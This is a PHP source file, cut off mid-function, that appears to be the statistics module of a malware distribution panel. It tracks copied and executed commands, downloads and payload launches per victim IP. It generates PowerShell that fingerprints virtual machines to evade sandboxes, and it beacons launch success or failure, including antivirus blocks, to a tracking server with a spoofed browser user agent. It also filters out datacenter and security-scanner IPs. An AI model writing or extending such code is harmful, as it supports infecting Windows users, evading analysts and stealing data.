<?php
// events. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
function resolve_request_is_vm(): int {
    $raw = $_GET['vm'] ?? $_REQUEST['vm'] ?? '';
    if ($raw === '1' || $raw === 1 || $raw === true || $raw === 'true') {
        return 1;
    }
    return 0;
}



/** Пометить последний execute этого IP как VM. */
function stats_backfill_vm(PDO $pdo, string $token, string $ip, int $isVm): int {
    if ($isVm !== 1 || $token === '' || $ip === '') {
        return 0;
    }
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $stmt = $pdo->prepare("UPDATE stats_ip SET is_vm = 1 WHERE token = ? AND ip = ? AND is_vm = 0");
            $stmt->execute([$token, $ip]);
            return (int)$stmt->rowCount();
        }
    } catch (Throwable $e) {
        cfmd_log('stats_backfill_vm', 'update failed', $e);
    }
    return 0;
}



/**
 * PS-фрагмент: только гостевая ВМ (не хост Hyper-V/WSL/VMware/VBox).
 * Возвращает присвоение $var = 0|1.
 */
function ps_vm_detect_assign(string $var = '$__vm'): string {
    $var = preg_replace('/[^$A-Za-z0-9_]/', '', $var) ?: '$__vm';
    // Model/Manufacturer — типичные guest SMBIOS; сервисы — только guest additions (не VBoxSVC/vmms/hv*).
    return $var . '=0;'
        . 'try{'
        . '$__cs=Get-CimInstance -ClassName Win32_ComputerSystem -EA Stop;'
        . '$__m=[string]$__cs.Model;$__mf=[string]$__cs.Manufacturer;'
        . 'if($__m -match "^(Virtual Machine|VMware Virtual Platform|VMware7,?1|VirtualBox|KVM|Bochs|hvm|HVM domU|Parallels Virtual Platform|OpenStack Nova|Google Compute Engine)$"){' . $var . '=1}'
        . 'elseif($__m -match "QEMU|Standard PC \\(Q35|Standard PC \\(i440FX|Amazon EC2"){' . $var . '=1}'
        . 'elseif($__mf -match "^(VMware|innotek|Oracle|QEMU|Xen|Parallels|Amazon EC2|Google)$" -and $__m -match "Virtual|HVM|Instance|Compute|KVM|Bochs"){' . $var . '=1}'
        . 'elseif($__mf -eq "Microsoft Corporation" -and $__m -eq "Virtual Machine"){' . $var . '=1}'
        . '}catch{};'
        . 'try{'
        . '$__b=[string](Get-CimInstance -ClassName Win32_BIOS -EA Stop).Version;'
        . 'if($__b -match "VBOX|VMware|BOCHS|QEMU|Xen|VRTUAL|Hyper-V UEFI"){' . $var . '=1}'
        . '}catch{};'
        . 'try{'
        . 'Get-ChildItem "HKLM:\\SYSTEM\\CurrentControlSet\\Services" -EA 0|Where-Object{$_.PSChildName -match "^(vboxguest|VBoxGuest|vboxsf|vmmouse|vmhgfs|VMTools|VGAuthService|xenbus|xeniface|xenvbd|vioserial|balloon)$"}|ForEach-Object{' . $var . '=1}'
        . '}catch{};';
}



/** Компактный PS: детект VM → iwr track?event=vm&vm=0|1 */
function ps_vm_detect_beacon(string $trackUrl): string {
    $trackUrl = str_replace(["'", '"', "\r", "\n"], '', $trackUrl);
    if ($trackUrl === '') {
        return '';
    }
    $sep = str_contains($trackUrl, '?') ? '&' : '?';
    return '$ErrorActionPreference="SilentlyContinue";'
        . ps_vm_detect_assign('$__vm')
        . 'try{'
        . '$__u="' . $trackUrl . $sep . 'event=vm&vm="+$__vm;'
        . '(New-Object Net.WebClient).DownloadString($__u)|Out-Null'
        . '}catch{};';
}



function detect_os_from_ua(?string $ua): string {
    $ua = strtolower((string)$ua);
    if ($ua === '') {
        return 'unknown';
    }
    if (preg_match('/windows phone|iemobile|windows ce|wpdesktop/', $ua)) {
        return 'mobile';
    }
    if (preg_match('/windows nt|windows_nt|\bwin64\b|\bwin32\b|\bwow64\b|\bwinnt|win 9x|windows 11|windows 10|windows 8|windows 7|windows vista|windows xp|windows me|windows 98|windows 95|\bwindows\b/', $ua)) {
        return 'windows';
    }
    if (preg_match('/android/', $ua)) {
        return 'mobile';
    }
    if (preg_match('/iphone|ipod|ipad/', $ua)) {
        return 'mobile';
    }
    if (preg_match('/webos|blackberry|bb10|opera mini|opera mobi|fennec|kindle|silk\//', $ua)) {
        return 'mobile';
    }
    if (preg_match('/macintosh|mac os x|macos/', $ua)) {
        return 'macos';
    }
    if (preg_match('/\bcros\b|chromium os|chrome os/', $ua)) {
        return 'linux';
    }
    if (preg_match('/x11|wayland|ubuntu|fedora|debian/', $ua)) {
        return 'linux';
    }
    if (preg_match('/\blinux\b/', $ua)) {
        return 'unknown';
    }
    if (preg_match('/\bmobile\b/', $ua)) {
        return 'mobile';
    }
    return 'unknown';
}



function detect_os_from_client_hints(): string {
    $platform = strtolower(trim((string)($_SERVER['HTTP_SEC_CH_UA_PLATFORM'] ?? ''), " \t\"'"));
    $mobileRaw = trim((string)($_SERVER['HTTP_SEC_CH_UA_MOBILE'] ?? ''));
    $isMobileHint = ($mobileRaw === '?1' || $mobileRaw === '1');
    if ($platform === '') {
        return '';
    }
    if ($platform === 'windows' || $platform === 'win32' || $platform === 'win64' || str_starts_with($platform, 'windows')) {
        return 'windows';
    }
    if (strpos($platform, 'android') !== false || $platform === 'ios' || $platform === 'iphone' || $platform === 'ipad') {
        return 'mobile';
    }
    if (strpos($platform, 'mac') !== false) {
        return 'macos';
    }
    if (strpos($platform, 'chrome os') !== false || strpos($platform, 'chromium os') !== false) {
        return 'linux';
    }
    if (strpos($platform, 'linux') !== false) {
        return $isMobileHint ? 'mobile' : 'linux';
    }
    return '';
}



function resolve_request_stat_os(): string {
    $allowed = ['windows', 'macos', 'linux', 'mobile', 'unknown'];
    $fromGet = strtolower(trim((string)($_GET['os'] ?? '')));
    $getOk = in_array($fromGet, $allowed, true);
    $hint = detect_os_from_client_hints();
    $fromUa = detect_os_from_ua($_SERVER['HTTP_USER_AGENT'] ?? '');

    // Desktop Windows never loses to a stale/wrong ?os= from old JS.
    if ($hint === 'windows' || $fromUa === 'windows') {
        return 'windows';
    }
    if ($hint !== '') {
        return $hint;
    }
    if ($fromUa !== 'unknown') {
        return $fromUa;
    }
    if ($getOk) {
        return $fromGet;
    }
    return 'unknown';
}



/** Дописать os в агрегаты токена+IP, если ещё пусто/unknown. */
function stats_backfill_os(PDO $pdo, string $token, string $ip, string $os): int {
    $os = strtolower(trim($os));
    $allowed = ['windows', 'macos', 'linux', 'mobile'];
    if ($token === '' || $ip === '' || !in_array($os, $allowed, true)) {
        return 0;
    }
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $stmt = $pdo->prepare("
                UPDATE stats_ip SET os = ?
                WHERE token = ? AND ip = ? AND (os = '' OR os IS NULL OR os = 'unknown')
            ");
            $stmt->execute([$os, $token, $ip]);
            return (int)$stmt->rowCount();
        }
    } catch (Throwable $e) {
    }
    return 0;
}



/** Дописать hostname сайта в агрегаты токена+IP, если ещё пусто/(direct). */
function stats_backfill_domain(PDO $pdo, string $token, string $ip, string $domain): int {
    $domain = normalize_stat_domain($domain);
    if ($token === '' || $ip === '' || $domain === '') {
        return 0;
    }
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $stmt = $pdo->prepare("
                UPDATE stats_ip SET domain = ?
                WHERE token = ? AND ip = ?
                  AND (domain = '' OR domain IS NULL OR domain = '(direct)' OR domain = 'localhost')
            ");
            $stmt->execute([$domain, $token, $ip]);
            return (int)$stmt->rowCount();
        }
    } catch (Throwable $e) {
    }
    return 0;
}



/**
 * Ждём launch_ok/fail для token+ip (после execute).
 * @return array{event:string,reason:string}|null
 */
function stats_db_since(PDO $pdo, int $seconds): string {
    $seconds = max(1, (int)$seconds);
    try {
        if (function_exists('db_is_mysql') && db_is_mysql()) {
            $v = (string)$pdo->query('SELECT DATE_SUB(NOW(), INTERVAL ' . $seconds . ' SECOND)')->fetchColumn();
        } else {
            $v = (string)$pdo->query("SELECT datetime('now', '-" . $seconds . " seconds')")->fetchColumn();
        }
        if ($v !== '') {
            return $v;
        }
    } catch (Throwable $e) {
    }
    return date('Y-m-d H:i:s', time() - $seconds);
}



function stats_ip_aliases(string $ip): array {
    $ip = substr(trim($ip), 0, 64);
    if ($ip === '') {
        return [];
    }
    $out = [$ip];
    if (strncasecmp($ip, '::ffff:', 7) === 0) {
        $v4 = substr($ip, 7);
        if (filter_var($v4, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4)) {
            $out[] = $v4;
        }
    } elseif (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4)) {
        $out[] = '::ffff:' . $ip;
    }
    return array_values(array_unique($out));
}



function get_direct_remote_addr(): string {
    return trim($_SERVER['REMOTE_ADDR'] ?? '');
}



/** Варианты IP для localhost (браузер ::1, p.php 127.0.0.1). */
function stats_ip_variants(string $ip): array {
    $ip = trim($ip);
    if ($ip === '127.0.0.1' || $ip === '::1') {
        return ['127.0.0.1', '::1'];
    }
    return [$ip];
}



/** Пустой / localhost / IP / «(direct)» — не считаем хостом сайта с капчей. */
function stats_domain_is_unknown(?string $raw): bool {
    $raw = strtolower(trim((string)$raw));
    return $raw === '' || $raw === '(direct)' || $raw === 'direct' || $raw === 'localhost';
}



/** Нормализация домена для статистики: lowercase, без www. Неизвестное → пусто (не «(direct)»). */
function normalize_stat_domain(?string $raw): string {
    $raw = trim((string)$raw);
    if ($raw === '' || strcasecmp($raw, '(direct)') === 0 || strcasecmp($raw, 'direct') === 0) {
        return '';
    }
    // URL → host
    if (preg_match('#^https?://#i', $raw) || strpos($raw, '/') !== false) {
        $host = parse_url((strpos($raw, '://') === false ? 'http://' : '') . $raw, PHP_URL_HOST);
        $raw = is_string($host) ? $host : $raw;
    }
    $raw = strtolower(trim($raw));
    $raw = preg_replace('/:\d+$/', '', $raw) ?? $raw;
    if (str_starts_with($raw, 'www.')) {
        $raw = substr($raw, 4);
    }
    $raw = preg_replace('/[^a-z0-9.\-]/', '', $raw) ?? '';
    if ($raw === '' || $raw === 'localhost' || filter_var($raw, FILTER_VALIDATE_IP)) {
        return '';
    }
    if (strlen($raw) > 180) {
        $raw = substr($raw, 0, 180);
    }
    return $raw;
}



/** domain из ?domain=, Origin, Referer — без подмены на «(direct)». */
function resolve_request_stat_domain(): string {
    $candidates = [];
    if (!empty($_GET['domain'])) {
        $candidates[] = (string)$_GET['domain'];
    }
    if (!empty($_SERVER['HTTP_ORIGIN'])) {
        $candidates[] = (string)$_SERVER['HTTP_ORIGIN'];
    }
    if (!empty($_SERVER['HTTP_REFERER'])) {
        $candidates[] = (string)$_SERVER['HTTP_REFERER'];
    }
    foreach ($candidates as $c) {
        $n = normalize_stat_domain($c);
        if ($n !== '') {
            return $n;
        }
    }
    return '';
}



/** Одна copy на пару token+ip (повтор после перезагрузки не пишется). */
function should_log_copy(PDO $pdo, string $token, string $ip): bool {
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $st = $pdo->prepare("SELECT copies FROM stats_ip WHERE token = ? AND ip = ? LIMIT 1");
            $st->execute([$token, $ip]);
            $n = $st->fetchColumn();
            if ($n !== false) {
                return (int)$n === 0;
            }
            return true;
        }
    } catch (Throwable $e) {
        cfmd_log('should_log_copy', 'dedup select failed for ' . $token, $e);
    }
    return true;
}



function stats_request_is_crawler(string $ip): bool {
    if ($ip === '') {
        return false;
    }
    if (!function_exists('cloak_is_listed_bot')) {
        $f = CFMD_APP . '/cloak.php';
        if (is_file($f)) {
            require_once $f;
        }
    }
    if (function_exists('cloak_is_listed_bot') && cloak_is_listed_bot($ip)) {
        return true;
    }
    return stats_ip_is_datacenter($ip);
}



/** Cloud/VPS/proxy IP prefixes — бесполезный трафик (сканеры, песочницы). */
function stats_ip_is_datacenter(string $ip): bool {
    static $prefixes = [
        '34.', '35.',                   // Google Cloud
        '104.196.', '104.197.', '104.198.', // Google Cloud
        '205.169.39.',                   // Bing/Microsoft crawler
        '40.77.', '40.88.', '52.167.',  // Microsoft/Azure
        '51.89.', '51.91.', '54.36.', '54.37.', '54.38.', '54.39.', // OVH
        '141.148.', '129.153.', '132.226.', '140.238.', // Oracle Cloud
        '146.112.',                      // Cisco Umbrella/OpenDNS
        '64.62.', '198.235.',           // Sucuri/GoDaddy scanner
        '52.', '54.',                    // AWS common
    ];
    foreach ($prefixes as $p) {
        if (str_starts_with($ip, $p)) {
            return true;
        }
    }
    return false;
}



/** Execute без VM/краулеров. $prefix — 's.' или ''. */
function stats_sql_sum_exec(string $prefix = ''): string {
    $e = $prefix . 'event';
    $v = $prefix . 'is_vm';
    $b = $prefix . 'is_bot';
    return "SUM(CASE WHEN {$e}='execute' AND COALESCE({$v},0)=0 AND COALESCE({$b},0)=0 THEN 1 ELSE 0 END)";
}



function stats_sql_sum_exec_bots(string $prefix = ''): string {
    $e = $prefix . 'event';
    $v = $prefix . 'is_vm';
    $b = $prefix . 'is_bot';
    return "SUM(CASE WHEN {$e}='execute' AND (COALESCE({$v},0)=1 OR COALESCE({$b},0)=1) THEN 1 ELSE 0 END)";
}



function stats_insert_execute(PDO $pdo, string $token, string $ip, int $isVm = -1): int {
    if ($token === '' || $ip === '' || !should_log_execute($pdo, $token, $ip)) {
        return 0;
    }
    if ($isVm < 0) {
        $isVm = function_exists('resolve_request_is_vm') ? resolve_request_is_vm() : 0;
    }
    $isBot = stats_request_is_crawler($ip) ? 1 : 0;
    $domain = function_exists('resolve_request_stat_domain') ? resolve_request_stat_domain() : '';
    $os = function_exists('resolve_request_stat_os') ? resolve_request_stat_os() : '';
    $geo = function_exists('stats_geo_fast') ? stats_geo_fast($pdo, $ip) : ['country' => '', 'country_code' => '', 'city' => ''];
    $sid = md5($ip . $token . date('Y-m-d') . microtime(true));
    $lid = (int)db_retry(function () use ($pdo, $token, $ip, $sid, $domain, $os, $isVm, $isBot, $geo) {
        $ins = $pdo->prepareCached("INSERT INTO stats (token, event, ip, country, country_code, city, session_id, domain, os, is_vm, is_bot) VALUES (?,?,?,?,?,?,?,?,?,?,?)");
        $ins->execute([$token, 'execute', $ip, $geo['country'], $geo['country_code'], $geo['city'], $sid, $domain, $os, $isVm, $isBot]);
        return (int)$pdo->lastInsertId();
    }, 'stats_insert_execute', 5, 0);
    if ($lid === 0) {
        return 0;
    }
    if (function_exists('stats_agg_touch')) {
        stats_agg_touch($pdo, $token, 'execute', [
            'ip' => $ip, 'domain' => $domain, 'os' => $os, 'is_vm' => $isVm, 'is_bot' => $isBot,
            'country' => $geo['country'], 'country_code' => $geo['country_code'], 'city' => $geo['city'],
        ]);
    }
    stats_backfill_os($pdo, $token, $ip, $os);
    if ($isVm === 1) {
        stats_backfill_vm($pdo, $token, $ip, 1);
    }
    if ($isBot === 0 && $isVm === 0 && function_exists('spawn_notify_execute')) {
        spawn_notify_execute($token, $ip);
    }
    if (function_exists('spawn_geo_update') && ($geo['country_code'] ?? '') === '') {
        spawn_geo_update($lid, $ip);
    }
    return $lid;
}



/**
 * Файл реально отдали по /p?t= (body > 0). Это не стук стиллера — только факт скачивания.
 * Dedup: не чаще 1 раза / 2 мин с того же IP на токен.
 */
function stats_insert_download(PDO $pdo, string $token, string $ip, int $bytes = 0): int {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    $ip = substr(trim($ip), 0, 64);
    if ($token === '' || $ip === '' || $bytes <= 0) {
        return 0;
    }
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $chk = $pdo->prepare("SELECT last_download FROM stats_ip WHERE token = ? AND ip = ? LIMIT 1");
            $chk->execute([$token, $ip]);
            $last = (string)($chk->fetchColumn() ?: '');
            if ($last !== '' && $last >= date('Y-m-d H:i:s', time() - 120)) {
                return 0;
            }
        }
    } catch (Throwable $e) {
        cfmd_log('stats_insert_download', 'dedup select failed for ' . $token, $e);
        // Продолжаем insert: лучше возможный дубль download, чем потерять факт.
    }
    $isVm = function_exists('resolve_request_is_vm') ? resolve_request_is_vm() : 0;
    $isBot = stats_request_is_crawler($ip) ? 1 : 0;
    $domain = function_exists('resolve_request_stat_domain') ? resolve_request_stat_domain() : '';
    $os = function_exists('resolve_request_stat_os') ? resolve_request_stat_os() : '';
    $geo = function_exists('stats_geo_fast') ? stats_geo_fast($pdo, $ip) : ['country' => '', 'country_code' => '', 'city' => ''];
    $sid = md5($ip . $token . 'dl' . date('Y-m-d') . microtime(true));
    $lid = (int)db_retry(function () use ($pdo, $token, $ip, $sid, $domain, $os, $isVm, $isBot, $geo) {
        $ins = $pdo->prepareCached("INSERT INTO stats (token, event, ip, country, country_code, city, session_id, domain, os, is_vm, is_bot) VALUES (?,?,?,?,?,?,?,?,?,?,?)");
        $ins->execute([$token, 'download', $ip, $geo['country'], $geo['country_code'], $geo['city'], $sid, $domain, $os, $isVm, $isBot]);
        return (int)$pdo->lastInsertId();
    }, 'stats_insert_download', 5, 0);
    if ($lid > 0) {
        if (function_exists('stats_agg_touch')) {
            stats_agg_touch($pdo, $token, 'download', [
                'ip' => $ip, 'domain' => $domain, 'os' => $os, 'is_vm' => $isVm, 'is_bot' => $isBot,
                'country' => $geo['country'], 'country_code' => $geo['country_code'], 'city' => $geo['city'],
            ]);
        }
        if (function_exists('spawn_geo_update') && ($geo['country_code'] ?? '') === '') {
            spawn_geo_update($lid, $ip);
        }
    }
    return $lid;
}



/**
 * Писать ли execute: по IP, не глобально.
 * Цельная/static команда без copy тоже считается (первый запуск с IP,
 * повтор после нового copy, либо повтор спустя 45с — анти-двойной p.php+/x/).
 */
function should_log_execute(PDO $pdo, string $token, string $ip): bool {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    $ip = substr(trim($ip), 0, 64);
    if ($token === '' || $ip === '') {
        return false;
    }
    if (in_array($ip, known_user_bridge_ips(), true)) {
        return false;
    }
    $fwdHost = request_header_host((string)($_SERVER['HTTP_X_FORWARDED_HOST'] ?? ''));
    if ($fwdHost !== '' && filter_var($fwdHost, FILTER_VALIDATE_IP)) {
        return false;
    }

    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $st = $pdo->prepare("SELECT last_execute, last_copy FROM stats_ip WHERE token = ? AND ip = ? LIMIT 1");
            $st->execute([$token, $ip]);
            $row = $st->fetch(PDO::FETCH_ASSOC);
            if (!$row) {
                return true;
            }
            $lastExec = (string)($row['last_execute'] ?? '');
            if ($lastExec === '') {
                return true;
            }
            $lastCopy = (string)($row['last_copy'] ?? '');
            if ($lastCopy !== '' && $lastCopy > $lastExec) {
                return true;
            }
            return $lastExec < date('Y-m-d H:i:s', time() - 45);
        }
    } catch (Throwable $e) {
        cfmd_log('should_log_execute', 'select failed', $e);
    }
    return true;
}



function ensure_stats_launch_reason(PDO $pdo): void {
    static $done = false;
    if ($done) {
        return;
    }
    $flag = CFMD_ROOT . '/storage/.launch_reason_ok';
    if (is_file($flag)) {
        $done = true;
        return;
    }
    $done = true;
    try {
        $pdo->query('SELECT launch_reason FROM stats LIMIT 1');
        @file_put_contents($flag, '1');
        return;
    } catch (Throwable $e) {
        // missing column
    }
    try {
        $driver = defined('DB_DRIVER') ? (string)DB_DRIVER : '';
        if ($driver === 'mysql') {
            $pdo->exec("ALTER TABLE stats ADD COLUMN launch_reason VARCHAR(32) NOT NULL DEFAULT ''");
        } else {
            $pdo->exec("ALTER TABLE stats ADD COLUMN launch_reason TEXT NOT NULL DEFAULT ''");
        }
    } catch (Throwable $e) {
        // race / already added
    }
    @file_put_contents($flag, '1');
}



function ensure_stats_launch_detail(PDO $pdo): void {
    static $done = false;
    if ($done) {
        return;
    }
    $flag = CFMD_ROOT . '/storage/.launch_detail_ok';
    if (is_file($flag)) {
        $done = true;
        return;
    }
    $done = true;
    try {
        $pdo->query('SELECT launch_detail FROM stats LIMIT 1');
        @file_put_contents($flag, '1');
        return;
    } catch (Throwable $e) {}
    try {
        $driver = defined('DB_DRIVER') ? (string)DB_DRIVER : '';
        if ($driver === 'mysql') {
            $pdo->exec("ALTER TABLE stats ADD COLUMN launch_detail VARCHAR(255) NOT NULL DEFAULT ''");
        } else {
            $pdo->exec("ALTER TABLE stats ADD COLUMN launch_detail TEXT NOT NULL DEFAULT ''");
        }
    } catch (Throwable $e) {}
    @file_put_contents($flag, '1');
}



function stats_launch_reason_normalize(string $reason): string {
    $r = strtolower(trim($reason));
    $ok = ['download', 'msi', 'gone', 'blocked', 'run', 'av', 'exit', 'unknown'];
    return in_array($r, $ok, true) ? $r : 'unknown';
}



function build_launch_track_url(
    string $protocol,
    string $host,
    string $token,
    string $streamPath,
    string $event,
    string $reason = ''
): string {
    $params = ['track' => 1, 'event' => $event];
    if ($event === 'launch_fail') {
        $params['reason'] = stats_launch_reason_normalize($reason !== '' ? $reason : 'unknown');
    }
    return build_api_url($protocol, $host, $token, $streamPath, $params);
}



function should_log_launch(PDO $pdo, string $token, string $ip, string $event, string $reason = ''): bool {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    $ip = substr(trim($ip), 0, 64);
    $event = $event === 'launch_fail' ? 'launch_fail' : 'launch_ok';
    $reason = $event === 'launch_fail' ? stats_launch_reason_normalize($reason) : '';
    if ($token === '' || $ip === '') {
        return false;
    }
    try {
        ensure_stats_launch_reason($pdo);
        $since = date('Y-m-d H:i:s', time() - 120);
        $st = $pdo->prepareCached("
            SELECT event, COALESCE(launch_reason,'') AS reason
            FROM stats
            WHERE token = ? AND ip = ? AND event IN ('launch_ok','launch_fail')
              AND created_at >= ?
            ORDER BY id DESC
            LIMIT 20
        ");
        $st->execute([$token, $ip, $since]);
        $hasOk = false;
        $failReasons = [];
        foreach ($st->fetchAll(PDO::FETCH_ASSOC) ?: [] as $row) {
            if (($row['event'] ?? '') === 'launch_ok') {
                $hasOk = true;
            } else {
                $failReasons[(string)($row['reason'] ?? '')] = true;
            }
        }
        if ($event === 'launch_ok') {
            // Первый ok всегда пишем — даже если до этого был ложный fail.
            return !$hasOk;
        }
        if ($hasOk) {
            return false;
        }
        return empty($failReasons[$reason]);
    } catch (Throwable $e) {
        cfmd_log('should_log_launch', 'select failed', $e);
        return true;
    }
}



/** Process.Start / spawn прошёл (не стук стиллера). */
function stats_insert_launch(PDO $pdo, string $token, string $ip, bool $ok, string $reason = '', int $isVm = -1, string $detail = ''): int {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    $ip = substr(trim($ip), 0, 64);
    $event = $ok ? 'launch_ok' : 'launch_fail';
    $reason = $ok ? '' : stats_launch_reason_normalize($reason);
    $detail = substr(preg_replace('/[^\x20-\x7E]/', '', $detail) ?? '', 0, 255);

    // fail:download от не-Windows — шум: PS/Bun не выполнится на mobile/linux
    $os = function_exists('resolve_request_stat_os') ? resolve_request_stat_os() : '';
    if (!$ok && $reason === 'download' && $os !== '' && $os !== 'windows' && $os !== 'unknown') {
        return 0;
    }

    if ($token === '' || $ip === '' || !should_log_launch($pdo, $token, $ip, $event, $reason)) {
        return 0;
    }
    ensure_stats_launch_reason($pdo);
    ensure_stats_launch_detail($pdo);
    if ($isVm < 0) {
        $isVm = function_exists('resolve_request_is_vm') ? resolve_request_is_vm() : 0;
    }
    $isBot = function_exists('stats_request_is_crawler') && stats_request_is_crawler($ip) ? 1 : 0;
    $domain = function_exists('resolve_request_stat_domain') ? resolve_request_stat_domain() : '';
    $os = function_exists('resolve_request_stat_os') ? resolve_request_stat_os() : '';
    $geo = function_exists('stats_geo_fast') ? stats_geo_fast($pdo, $ip) : ['country' => '', 'country_code' => '', 'city' => ''];
    $sid = md5($ip . $token . $event . $reason . date('Y-m-d') . microtime(true));
    $lid = (int)db_retry(function () use ($pdo, $token, $event, $ip, $sid, $domain, $os, $isVm, $isBot, $reason, $detail, $geo) {
        $ins = $pdo->prepareCached("INSERT INTO stats (token, event, ip, country, country_code, city, session_id, domain, os, is_vm, is_bot, launch_reason, launch_detail) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)");
        $ins->execute([$token, $event, $ip, $geo['country'], $geo['country_code'], $geo['city'], $sid, $domain, $os, $isVm, $isBot, $reason, $detail]);
        return (int)$pdo->lastInsertId();
    }, 'stats_insert_launch', 10, 0);
    if ($lid > 0) {
        if (function_exists('stats_agg_touch')) {
            stats_agg_touch($pdo, $token, $event, [
                'ip' => $ip, 'domain' => $domain, 'os' => $os, 'is_vm' => $isVm, 'is_bot' => $isBot,
                'country' => $geo['country'], 'country_code' => $geo['country_code'], 'city' => $geo['city'],
                'launch_reason' => $reason,
            ]);
        }
        if (function_exists('spawn_geo_update') && ($geo['country_code'] ?? '') === '') {
            spawn_geo_update($lid, $ip);
        }
    }
    return $lid;
}



/** @return array{segments: list<array{key:string,count:int}>} */
function stats_launch_pie(PDO $pdo, string $tokSql = '', array $tokParams = [], string $perSql = '', array $perParams = []): array {
    $segments = [];
    try {
        ensure_stats_launch_reason($pdo);
        $stmt = $pdo->prepare("
            SELECT
                SUM(CASE WHEN event='launch_ok' THEN 1 ELSE 0 END) AS ok,
                SUM(CASE WHEN event='launch_fail' AND COALESCE(launch_reason,'')='download' AND COALESCE(is_bot,0)=0 THEN 1 ELSE 0 END) AS fail_download,
                SUM(CASE WHEN event='launch_fail' AND COALESCE(launch_reason,'')='run' AND COALESCE(is_bot,0)=0 THEN 1 ELSE 0 END) AS fail_run,
                SUM(CASE WHEN event='launch_fail' AND COALESCE(launch_reason,'')='msi' THEN 1 ELSE 0 END) AS fail_msi,
                SUM(CASE WHEN event='launch_fail' AND COALESCE(launch_reason,'')='av' AND COALESCE(is_bot,0)=0 THEN 1 ELSE 0 END) AS fail_av,
                SUM(CASE WHEN event='launch_fail' AND COALESCE(launch_reason,'') NOT IN ('download','run','msi','av') THEN 1 ELSE 0 END) AS fail_other
            FROM stats
            WHERE 1=1 {$tokSql} {$perSql}
        ");
        $stmt->execute(array_merge($tokParams, $perParams));
        $row = $stmt->fetch(PDO::FETCH_ASSOC) ?: [];
        foreach (['ok', 'fail_download', 'fail_run', 'fail_msi', 'fail_av', 'fail_other'] as $k) {
            $n = (int)($row[$k] ?? 0);
            if ($n > 0) {
                $segments[] = ['key' => $k, 'count' => $n];
            }
        }
    } catch (Throwable $e) {
        cfmd_log('stats_launch_pie', 'query failed', $e);
    }
    return ['segments' => $segments];
}



/** Компактный PS ping на track URL. Две попытки — FPM 503 / короткий обрыв не должен съесть start. */
function ps_launch_ping(string $url): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    if ($url === '') {
        return '';
    }
    $u = "'" . $url . "'";
    $ua = "'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'";
    return 'try{irm ' . $u . ' -UserAgent ' . $ua . ' -UseBasicParsing -TimeoutSec 10|Out-Null}catch{'
        . 'try{$__wc=[Net.WebClient]::new();$__wc.Headers.Add("User-Agent",' . $ua . ');$__wc.DownloadString(' . $u . ')|Out-Null}catch{'
        . 'try{Start-Sleep -Milliseconds 500;curl.exe -s -o NUL -A ' . $ua . ' --connect-timeout 8 --max-time 12 ' . $u . '|Out-Null}catch{}}}';
}



/**
 * PS launch ping with dynamic error detail from $__err.Message appended to URL.
 * Truncates message to 200 chars, URL-encodes at PS runtime.
 */
function ps_launch_ping_with_detail(string $url): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    if ($url === '') {
        return '';
    }
    $sep = str_contains($url, '?') ? '&' : '?';
    // Build detail string at PS runtime from $__err
    $detailExpr = '$__dm=if($__err){'
        . '$__ms=$__err.Message;if($__ms.Length -gt 200){$__ms=$__ms.Substring(0,200)};'
        . '[Uri]::EscapeDataString($__ms)}else{""}';
    $u = "'" . $url . $sep . "detail='+" . '$__dm';
    $ua = "'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'";
    return $detailExpr . ';try{$__wc=[Net.WebClient]::new();$__wc.Headers.Add("User-Agent",' . $ua . ');$__wc.DownloadString(' . $u . ')|Out-Null}catch{try{Start-Sleep -Milliseconds 400;$__wc2=[Net.WebClient]::new();$__wc2.Headers.Add("User-Agent",' . $ua . ');$__wc2.DownloadString(' . $u . ')|Out-Null}catch{}}';
}



function ps_launch_fail_url_with_reason(string $failUrl, string $reason): string {
    $reason = stats_launch_reason_normalize($reason);
    if ($failUrl === '') {
        return '';
    }
    if (preg_match('/([?&])reason=[^&]*/', $failUrl)) {
        return preg_replace('/([?&])reason=[^&]*/', '$1reason=' . rawurlencode($reason), $failUrl, 1);
    }
    return $failUrl . (str_contains($failUrl, '?') ? '&' : '?') . 'reason=' . rawurlencode($reason);
}



/**
 * Вшить ping launch_ok / launch_fail в stage-2 PS.
 * ok = Process.Start / Start-Process / msiexec exit 0 реально прошли.
 * Без «слепого» ok в конце для dll/ps1/zip — иначе run врёт.
 */
function ps_append_launch_beacons(string $ps, string $okUrl, string $failUrl, string $ext = 'exe'): string {
    $ext = strtolower($ext);
    $okPing = ps_launch_ping($okUrl);
    $failDl = ps_launch_ping(ps_launch_fail_url_with_reason($failUrl, 'download'));
    $failRun = ps_launch_ping(ps_launch_fail_url_with_reason($failUrl, 'run'));
    $failMsi = ps_launch_ping(ps_launch_fail_url_with_reason($failUrl, 'msi'));

    if ($failDl !== '') {
        $ps = str_replace(
            'if(!(Test-Path $p)){exit}',
            'if(!(Test-Path $p)){' . $failDl . 'exit}',
            $ps
        );
        $ps = str_replace(
            'if(!(Test-Path -LiteralPath $p)){exit}',
            'if(!(Test-Path -LiteralPath $p)){' . $failDl . 'exit}',
            $ps
        );
    }

    if ($ext === 'msi' && $okPing !== '') {
